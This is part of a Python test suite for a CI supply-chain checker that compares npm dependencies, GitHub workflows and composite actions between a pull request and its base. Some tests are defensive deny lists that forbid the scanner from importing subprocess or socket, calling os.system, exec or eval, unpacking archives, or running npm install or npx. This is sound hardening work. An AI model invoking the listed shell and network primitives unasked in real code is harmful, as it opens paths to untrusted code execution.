                    ("ACTIONS-NEW-OWNER", "someone/tool", path + " uses it, and no workflow or local action this check "
                     "could read on the base uses anything from someone"), added])
                for other in ({"other/action.yml": action(step)}, {".github/workflows/other.yml": workflow(step)}):
                    self.assertEqual(self.found_at(dict(base, **other), dict(head, **other)), [added])

    def test_an_action_in_the_workflows_folder_is_told_by_its_keys(self):
        base = {CI: workflow(CHECKOUT)}
        self.assertEqual(self.found_at(base, dict(base, **{IN_WORKFLOWS: action("actions/cache@" + SHA)})),
                         [("ACTIONS-ADDED", "actions/cache", "added at " + SHA + " in " + IN_WORKFLOWS)])
        for text in (NODE, DOCKER):
            self.assertEqual(self.found_at(base, dict(base, **{IN_WORKFLOWS: text})), [])
        # A workflow can have that name too, and its permissions still count.
        self.assertEqual([rule for rule, _p, _d in self.found_at(
            {IN_WORKFLOWS: workflow(CHECKOUT)}, {IN_WORKFLOWS: workflow(CHECKOUT, "actions/cache@v4", top=WRITE)})],
            ["ACTIONS-PERMISSIONS", "ACTIONS-UNPINNED", "ACTIONS-ADDED"])
        for text in (workflow(CHECKOUT) + "runs:\n  using: composite\n", workflow(CHECKOUT) + "Runs:\n  using: composite\n",
                     action(CHECKOUT) + "JOBS:\n  x: y\n"):
            found = self.found_at({IN_WORKFLOWS: workflow(CHECKOUT)}, {IN_WORKFLOWS: text})
            self.assertEqual([one[:2] for one in found], [("ACTIONS-UNREADABLE", IN_WORKFLOWS)])
            self.assertIn("both runs and jobs", found[0][2])

    def test_a_workflow_that_becomes_an_action_and_the_reverse(self):
        asks, uses = {IN_WORKFLOWS: workflow(CHECKOUT, top=WRITE)}, {IN_WORKFLOWS: action(CHECKOUT)}
        self.assertEqual(self.found_at(asks, uses), [])  # an action has no permissions block to have lost
        self.assertEqual(self.found_at(uses, asks), [(
            "ACTIONS-PERMISSIONS", IN_WORKFLOWS,
            "the workflow now asks for contents: write, and had no permissions block on the base")])

    def test_what_isnt_reported(self):
        old, bad = action("actions/checkout@v4"), {"bad/action.yml": "runs: &a\n  using: composite\n"}
        for name, base, head in (
                ("a JavaScript action", {}, {TOOL: NODE}),
                ("a Docker action", {TOOL: NODE}, {TOOL: DOCKER}),
                ("folders with an action's name", {}, {"action.yml/notes.txt": "x", "tools/action.yaml/notes.txt": "x"}),
                ("runs on one line", {TOOL: NODE}, {TOOL: "name: x\nruns: {using: node20, main: index.js}\n"}),
                ("a file with no runs", {}, {TOOL: "name: x\n"}),
                ("steps that only run commands", {}, {TOOL: action()}),
                ("a local action", {TOOL: old}, {TOOL: action("actions/checkout@v4", "./tools/other")}),
                ("an unpinned reference in a file edited elsewhere", {TOOL: old}, {TOOL: old.replace("echo", "printf")}),
                ("another file name", {}, {"tools/myaction.yml": action("a/b@v1"), "tools/action.yml.txt": action("a/b@v1")}),
                ("git's own folder", {}, {"x/.git/action.yml": action("a/b@v1")}),
                ("installed packages", {}, {"x/node_modules/y/action.yml": action("a/b@v1")})):
            with self.subTest(name=name):  # beside one nobody changed, that can't be read
                self.assertEqual(self.found_at(dict(base, **bad), dict(head, **bad)), [])

    def test_the_summary_says_whether_a_local_action_changed(self):
        self.found_at({TOOL: NODE}, {TOOL: NODE + "# edited\n"})
        self.assertNotIn("No change", self.summary)
        self.assertIn("local actions", self.summary)
        self.found_at({TOOL: NODE}, {TOOL: NODE})
        self.assertIn("No change", self.summary)

    def test_what_the_reader_cant_follow_is_reported(self):
        steps = "runs:\n  using: composite\n  steps: "
        for name, text in (
                ("an anchor", action("&a a/b@v1")), ("not UTF-8", action().encode("utf-8") + b"# \xff\n"),
                ("steps in brackets", steps + "[{uses: a/b@v1}]\n"), ("steps with nothing in them", steps + "\n"),
                ("steps that aren't a list", steps + "\n    uses: a/b@v1\n"),
                ("a step in brackets", action(steps="    - {uses: a/b@v1}\n")),
                ("a uses in another case", action(steps="    - Uses: a/b@v1\n")),
                ("steps in another case", action().replace("steps", "Steps")),
                ("runs in another case", action().replace("runs", "Runs")),
                ("runs as a list", "runs:\n  - uses: a/b@v1\n"), ("runs as text", "runs: composite\n"),
                ("runs in square brackets", "runs: [a]\n"), ("an empty file", ""),
                ("one line with steps", "runs: {using: composite, steps: [{uses: a/b@v1}]}\n"),
                ("one line with steps in another case", "runs: {using: composite, STEPS: [{uses: a/b@v1}]}\n"),
                ("one line with an escape", 'runs: {using: composite, "st\\u0065ps": [{uses: a/b@v1}]}\n'),
                ("one line with an alias", "x: [&k steps]\nruns: {using: composite, *k : [{uses: a/b@v1}]}\n")):
            with self.subTest(name=name):
                # Another changed action still gets its findings.
                found = self.found_at({TOOL: action(CHECKOUT), "action.yml": action(CHECKOUT)},
                                      {TOOL: text, "action.yml": action("actions/checkout@" + OTHER_SHA)})
                self.assertEqual([one[:2] for one in found],
                                 [("ACTIONS-UNREADABLE", TOOL), ("ACTIONS-MOVED", "actions/checkout")])
                self.assertTrue(found[0][2].startswith("head/" + TOOL + " couldn't be read, so what changed in it wasn't "
                                                       "compared: "), found)

    def linked(self, place, target, base, head, sides=("head",)):
        """The findings between two sides, with a symlink at `place` in each of `sides`: to a folder outside both that
        has an action.yml, or to that file."""
        self.setUp()
        outside = self.dir / "outside"
        outside.mkdir()
        (outside / "action.yml").write_text(action("from-outside/tool@v1"))
        for side, files in (("base", base), ("head", head)):
            self.write_side(side, files, None)
            if side in sides:
                link = self.dir / side / place
                link.parent.mkdir(parents=True, exist_ok=True)
                try:
                    os.symlink(str(outside / target), str(link), target_is_directory=not target)
                except (OSError, NotImplementedError):
                    self.skipTest("this system can't make a symlink")
        result, report, summary = self.cli()
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertNotIn("from-outside", json.dumps(report) + summary)
        return [(f["rule"], f["package"], f["detail"]) for f in report["findings"]]

    def test_a_symlink_is_never_followed(self):
        for target in ("action.yml", ""):  # to a file, and to a folder
            with self.subTest(target=target):
                self.assertEqual(self.linked(TOOL, target, {TOOL: action(CHECKOUT)}, {}), [(
                    "ACTIONS-UNREADABLE", TOOL,
                    "head/" + TOOL + " couldn't be read, so what changed in it wasn't compared: it's a symlink")])
                self.assertEqual(self.linked(TOOL, target, {}, {}, ("base", "head")), [])
        self.assertEqual(self.linked("vendored", "", {}, {}), [])

    def test_a_symlinked_workflows_folder_doesnt_stop_the_actions(self):
        used, new = "someone/else@" + SHA, "someone/tool@" + SHA
        found = self.linked(".github/workflows", "", {CI: workflow(used), TOOL: action(CHECKOUT)},
                            {TOOL: action(CHECKOUT, new)})
        # The base's workflows were read, so their owner isn't a new one.
        self.assertEqual([one[:2] for one in found],
                         [("ACTIONS-UNREADABLE", ".github/workflows"), ("ACTIONS-ADDED", "someone/tool")])

    def unlisted(self, folder):
        """The findings when this folder of the head can't be listed, by either of the calls that list one."""
        def refusing(real):
            def listing(path="."):
                if str(path) == str(self.dir / "head" / folder):
                    raise PermissionError(13, "refused", str(path))
                return real(path)
            return listing
        with mock.patch.object(os, "listdir", refusing(os.listdir)), \
                mock.patch.object(os, "scandir", refusing(os.scandir)):
            return self.found_at({CI: workflow(CHECKOUT), TOOL: action(CHECKOUT)},
                                 {CI: workflow("actions/checkout@" + OTHER_SHA), TOOL: action("actions/checkout@" + OTHER_SHA)})

    def test_a_folder_that_cant_be_listed_costs_only_its_own_kind(self):
        moved = "{} to {} in ".format(SHA, OTHER_SHA)
        self.assertEqual(self.unlisted(".github/workflows"), [
            ("ACTIONS-UNREADABLE", ".github/workflows",
             "head/.github/workflows couldn't be listed (PermissionError), so no workflow was compared"),
            ("ACTIONS-MOVED", "actions/checkout", moved + TOOL)])
        no_action = "head/**/action.yml couldn't be listed ({}), so no local action was compared"
        self.assertEqual(self.unlisted("tools"), [
            ("ACTIONS-UNREADABLE", "**/action.yml", no_action.format("PermissionError")),
            ("ACTIONS-MOVED", "actions/checkout", moved + CI)])
        # Older Pythons walk folders by recursion, so ones nested deep enough stop the walk another way.
        with mock.patch.object(os, "walk", side_effect=RecursionError):
            found = self.found(workflow(CHECKOUT), workflow("actions/checkout@" + OTHER_SHA))
        self.assertIn(("ACTIONS-UNREADABLE", "**/action.yml", no_action.format("RecursionError")), found)
        self.assertIn(("ACTIONS-MOVED", "actions/checkout", moved + CI), found)


class RunsNothingAndUnpacksNothing(unittest.TestCase):
    def test_the_script_imports_no_process_module_and_only_urllib_for_the_network(self):
        tree_ = ast.parse(SCRIPT.read_text(encoding="utf-8"), feature_version=(3, 9))
        imported = set()
        for node in ast.walk(tree_):
            if isinstance(node, ast.Import):
                imported.update(alias.name.split(".")[0] for alias in node.names)
            elif isinstance(node, ast.ImportFrom):
                imported.add((node.module or "").split(".")[0])
        self.assertEqual(imported & {"subprocess", "socket", "urllib", "http", "ssl", "ftplib"}, {"urllib"})
        # Nor one that unpacks archives: it reads their headers itself.
        self.assertEqual(imported & {"tarfile", "zipfile", "shutil"}, set())

    def test_the_script_never_unpacks_an_archive(self):
        called = {node.func.attr for node in ast.walk(ast.parse(SCRIPT.read_text(encoding="utf-8")))
                  if isinstance(node, ast.Call) and isinstance(node.func, ast.Attribute)}
        self.assertEqual(called & {"extract", "extractall"}, set())

    def test_the_script_calls_no_shell(self):
        tree_ = ast.parse(SCRIPT.read_text(encoding="utf-8"))
        calls = set()
        for node in ast.walk(tree_):
            if isinstance(node, ast.Call):
                func = node.func
                if isinstance(func, ast.Attribute) and isinstance(func.value, ast.Name):
                    calls.add(func.value.id + "." + func.attr)
                elif isinstance(func, ast.Name):
                    calls.add(func.id)
        self.assertEqual(calls & {"os.system", "os.popen", "os.execv", "os.execvp", "os.spawnv", "eval", "exec"},
                         set())


def top_level_block(text, key):
    match = re.search(r"^{}:[ \t]*\n((?:[ \t]+\S.*\n?|[ \t]*\n)*)".format(re.escape(key)), text, re.M)
    return match.group(1) if match else None


def code_lines(text):
    return "\n".join(line for line in text.splitlines() if not line.lstrip().startswith("#"))


def steps(text):
    return re.split(r"(?m)^(?=      - )", text)[1:]


class Workflow(unittest.TestCase):
    def setUp(self):
        self.assertTrue(WORKFLOW.exists(), "examples/ci/npm-dep-diff.yml is missing")
        self.text = WORKFLOW.read_text()
        self.code = code_lines(self.text)

    def step(self, name):
        found = [s for s in steps(self.text) if "- name: " + name + "\n" in s]
        self.assertEqual(len(found), 1, name)
        return found[0]

    def test_it_runs_on_every_pull_request_and_when_its_base_branch_changes(self):
        triggers = top_level_block(self.text, "on")
        self.assertIsNotNone(triggers)
        self.assertRegex(triggers, r"(?m)^  pull_request:\s*$")
        self.assertIn("types: [opened, synchronize, reopened, edited]", triggers)
        self.assertNotIn("paths", triggers)  # GitHub holds only so many changed files against a filter
        self.assertNotIn("pull_request_target", self.code)

    def test_it_looks_at_every_file_the_script_reads(self):
        listed = re.search(r"for file in ([^;]+);", self.step("Does it change the npm files")).group(1).split()
        self.assertEqual(sorted(listed), sorted(["package.json", diff.NPMRC, diff.CONFIG] + list(diff.LOCKFILES)))

    def changed(self, edits):
        """What the step that looks for a change says, run as the runner runs it, when the pull request makes these
        edits: {path: its new text, or None to delete it}."""
        run = self.step("Does it change the npm files").split("        run: |\n", 1)[1]
        script = "\n".join(line[10:] for line in run.splitlines() if line.startswith(" " * 10))
        # A commit hook's GIT_DIR would point these commands at the repo being committed to.
        env = {key: value for key, value in os.environ.items() if not key.startswith("GIT_")}
        env.update(GIT_CONFIG_GLOBAL=os.devnull, GIT_CONFIG_NOSYSTEM="1")
        files = {"package.json": "{}\n", "README.md": "one\n", ".github/workflows/ci.yml": "one\n",
                 "tools/action.yml": "one\n"}
        with tempfile.TemporaryDirectory() as tmp:
            base, head, out = Path(tmp) / "base", Path(tmp) / "head", Path(tmp) / "output"

            def commit():
                for args in (["add", "-A"], ["-c", "user.name=t", "-c", "user.email=t@example.com", "-c",
                                             "commit.gpgsign=false", "commit", "-q", "-m", "x"]):
                    subprocess.run(["git"] + args, cwd=str(head), env=env, check=True, capture_output=True, timeout=60)
            for folder in (base, head):
                for name, text in files.items():
                    (folder / name).parent.mkdir(parents=True, exist_ok=True)
                    (folder / name).write_text(text)
            subprocess.run(["git", "init", "-q", "--template="], cwd=str(head), env=env, check=True, capture_output=True,
                           timeout=60)
            commit()
            for name, text in edits.items():
                if text is None:
                    (head / name).unlink()
                else:
                    (head / name).parent.mkdir(parents=True, exist_ok=True)
                    (head / name).write_text(text)
            commit()
            subprocess.run(["bash", "-e", "-c", script], cwd=tmp, env=dict(env, GITHUB_OUTPUT=str(out)), check=True,
                           capture_output=True, timeout=60)
            return out.read_text()

    # The step runs on ubuntu-latest. On Windows, the bash found first can be WSL's, with no Linux behind it.
    @unittest.skipUnless(os.name == "posix" and all(map(shutil.which, ("git", "bash", "cmp"))), "needs git, bash and cmp")
    def test_a_workflow_change_alone_runs_the_script(self):
        for edits, said in (({".github/workflows/ci.yml": "two\n"}, "true"), ({".github/workflows/new.yml": "new\n"}, "true"),
                            ({".github/workflows/ci.yml": None}, "true"), ({"package.json": "{ }\n"}, "true"),
                            ({"README.md": "two\n"}, "false")):
            with self.subTest(edits=edits):
                self.assertEqual(self.changed(edits), "changed=" + said + "\n")

    @unittest.skipUnless(os.name == "posix" and all(map(shutil.which, ("git", "bash", "cmp"))), "needs git, bash and cmp")
    def test_a_local_action_change_alone_runs_the_script(self):
        for edits, said in (({"tools/action.yml": "two\n"}, "true"), ({"tools/action.yml": None}, "true"),
                            ({"action.yml": "new\n"}, "true"), ({"a/b/action.yaml": "new\n"}, "true"),
                            ({"tools/myaction.yml": "new\n"}, "false")):
            with self.subTest(edits=edits):
                self.assertEqual(self.changed(edits), "changed=" + said + "\n")

    def test_an_older_run_cant_finish_last_and_a_stuck_one_ends(self):
        self.assertIn("cancel-in-progress: true", top_level_block(self.text, "concurrency"))
        self.assertRegex(self.code, r"timeout-minutes: \d+")
        self.assertIn("timeout 120 /tmp/osv-scanner scan", self.code)

    def test_the_base_is_the_one_the_pull_request_is_merged_into(self):
        self.assertIn("fetch-depth: 2", self.step("Check out the pull request"))
        # Two lines: in echo "sha=$(git ...)", a git that fails is an empty base, and the step still passes.
        self.assertRegex(self.step("Find the base it merges into"),
                         r"""\n {10}sha=\$\(git -C head rev-parse --verify 'HEAD\^1'\)\n {10}echo """)
        self.assertIn("ref: ${{ steps.base.outputs.sha }}", self.step("Check out the base"))

    def test_a_failed_download_or_upload_doesnt_fail_the_build(self):
        for name in ("Install osv-scanner", "Keep the JSON report", "Post the summary as one comment"):
            self.assertRegex(self.step(name), r"(?m)^        continue-on-error: true$", name)
        install = self.step("Install osv-scanner")
        self.assertLess(install.index("sha256sum -c"), install.index("chmod +x"))
        self.assertIn('[ "$INSTALLED" = "success" ]', self.step("Scan the base and head lockfiles"))

    def test_a_comparison_that_has_to_be_stopped_doesnt_fail_the_build(self):
        self.assertRegex(self.step("Compare the base and the pull request"),
                         r'timeout 300 python3 -I [^|]*\|\| echo "::warning::')

    def test_the_scan_reads_the_lockfile_npm_would(self):
        scan = self.step("Scan the base and head lockfiles")
        self.assertRegex(scan, r'\[ -s "\$side/npm-shrinkwrap.json" \][^\n]*\n\s+lock="\$side/npm-shrinkwrap.json"')
        self.assertIn('cp "$lock" "$dir/package-lock.json"', scan)

    def test_a_lockfile_with_no_packages_counts_as_nothing_found(self):
        self.assertRegex(self.code, r'if \[ "\$rc" -eq 128 \]; then\s+echo \'\{"results": \[\]\}\' > "\$out"')

    def test_an_old_report_never_stands_for_a_new_commit(self):
        post = self.step("Post the summary as one comment")
        self.assertIn("For commit $SHA", post)
        self.assertIn('post "$RUNNER_TEMP/comment.md" || post "$RUNNER_TEMP/short.md"', post)

    def test_it_asks_for_read_and_one_comment_and_nothing_else(self):
        block = top_level_block(self.text, "permissions")
        self.assertIsNotNone(block)
        granted = dict(re.findall(r"^\s+([a-z-]+):\s*(\S+)\s*$", block, re.M))
        self.assertEqual(granted, {"contents": "read", "pull-requests": "write"})
        self.assertEqual(len(re.findall(r"(?m)^\s*permissions:", self.code)), 1)

    def test_no_step_runs_a_package_manager(self):
        self.assertIsNone(re.search(r"\bnpm\s+(?:ci|install|i|run|exec|rebuild|test|pack|x)\b|\bnpx\b|\byarn\b"
                                    r"|\bpnpm\b|\bnode\s", self.code))

    def test_the_script_runs_from_the_base_not_the_pull_request(self):
        self.assertRegex(self.code, r"python3 -I base/\.github/scripts/npm_dep_diff\.py")
        self.assertNotIn("head/.github", self.code)

    def test_no_checkout_leaves_its_token_behind(self):
        checkouts = re.findall(r"uses:\s*actions/checkout@", self.code)
        self.assertEqual(len(checkouts), 2)
        self.assertEqual(len(re.findall(r"persist-credentials:\s*false", self.code)), 2)

    def test_osv_scanner_is_installed_as_deps_yml_installs_it(self):
        lines = [line.strip() for line in DEPS.read_text().splitlines()
                 if re.match(r"\s*(?:VERSION=|SHA256=|curl |echo \"\$\{SHA256\}|chmod \+x /tmp/osv)", line)]
        self.assertEqual(len(lines), 5)
        for line in lines:
            self.assertIn(line, self.text)

    def test_the_pull_request_cant_bring_its_own_scanner_config(self):
        # osv-scanner reads an osv-scanner.toml beside the lockfile, and one could ignore the very advisory the
        # pull request adds. Each lockfile is scanned as a copy in a folder of its own, with only the base's.
        self.assertNotIn("head/osv-scanner.toml", self.code)
        self.assertIn("base/osv-scanner.toml", self.code)
        scans = re.findall(r"osv-scanner scan source[^\n]*", self.code)
        self.assertEqual(len(scans), 1)
        self.assertIn('-L "$dir/package-lock.json"', scans[0])
        self.assertIn('dir="$RUNNER_TEMP/scan-$side"', self.code)

    def test_a_scanner_error_isnt_read_as_nothing_found(self):
        self.assertIn("|| rc=$?", self.code)
        self.assertNotIn("|| true", self.code)
        self.assertRegex(self.code, r'elif \[ "\$rc" -gt 1 \]; then\s+rm -f "\$out"')

    def test_a_base_without_the_script_skips_with_a_notice(self):
        ready = [s for s in steps(self.text) if "id: ready" in s]
        self.assertEqual(len(ready), 1)
        self.assertIn("base/.github/scripts/npm_dep_diff.py", ready[0])
        self.assertIn("::notice::", ready[0])
        later = steps(self.text)[steps(self.text).index(ready[0]) + 1:]
        self.assertTrue(later)
        for step in later:
            self.assertIn("if: steps.ready.outputs.ready == 'true'", step)

    def test_the_comment_edits_only_its_own_and_never_fails_the_build(self):
        comment = [s for s in steps(self.text) if "<!-- npm-dep-diff -->" in s]
        self.assertEqual(len(comment), 1)
        step = comment[0]
        self.assertRegex(step, r"(?m)^\s+continue-on-error:\s*true\s*$")
        self.assertIn('select(.user.login == "github-actions[bot]" and (.body | startswith("<!-- npm-dep-diff -->")))',
                      step)
        self.assertIn('echo "<!-- npm-dep-diff -->"', step)

    def test_the_report_is_kept_and_shown(self):
        self.assertRegex(self.code, r"uses:\s*actions/upload-artifact@[0-9a-f]{40}")
        self.assertIn('>> "$GITHUB_STEP_SUMMARY"', self.code)


if __name__ == "__main__":
    unittest.main()
